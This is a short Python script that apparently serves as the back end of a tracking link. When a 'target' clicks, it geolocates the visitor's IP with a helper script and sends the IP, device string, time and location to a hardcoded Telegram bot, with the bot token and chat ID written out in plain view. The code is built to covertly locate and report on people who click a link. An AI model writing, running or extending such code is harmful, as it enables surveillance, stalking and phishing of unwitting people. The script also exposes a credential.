import subprocess, requests, time

def escape_md(text):
    for char in ['_', '*', '[', ']', '(', ')', '~', '`', '>', '#', '+', '-', '=', '|', '{', '}', '.', '!']:
        text = text.replace(char, '\\' + char)
    return text

def send_to_telegram(track_id, ip, user_agent):
    try:
        geo_result = subprocess.run(
            ['python3', '/root/claude-shell/ip_geolocate.py', ip],
            capture_output=True, text=True, timeout=15
        )
        geolocation = geo_result.stdout
        geolocation = escape_md(geolocation)
        user_agent = escape_md(user_agent)
        
        message = f'🎯 TARGET CLICKED (ID: {track_id})\n\nIP: {ip}\nTime: {time.ctime()}\nDevice: {user_agent[:100]}...\n\nGEOLOCATION:\n{geolocation}'
        
        url = f'https://api.telegram.org/bot9257575034:AAG6uEGo4UyBIuNC6IcwqHWJDbXKUUlbzNU/sendMessage'
        payload = {'chat_id': '8335972628', 'text': message, 'parse_mode': 'MarkdownV2'}
        resp = requests.post(url, json=payload, timeout=10)
        print(f'Telegram response: {resp.status_code} - {resp.text}')
    except Exception as e:
        print(f'ERROR: {e}')

send_to_telegram('test123', '8.8.8.8', 'test-agent')
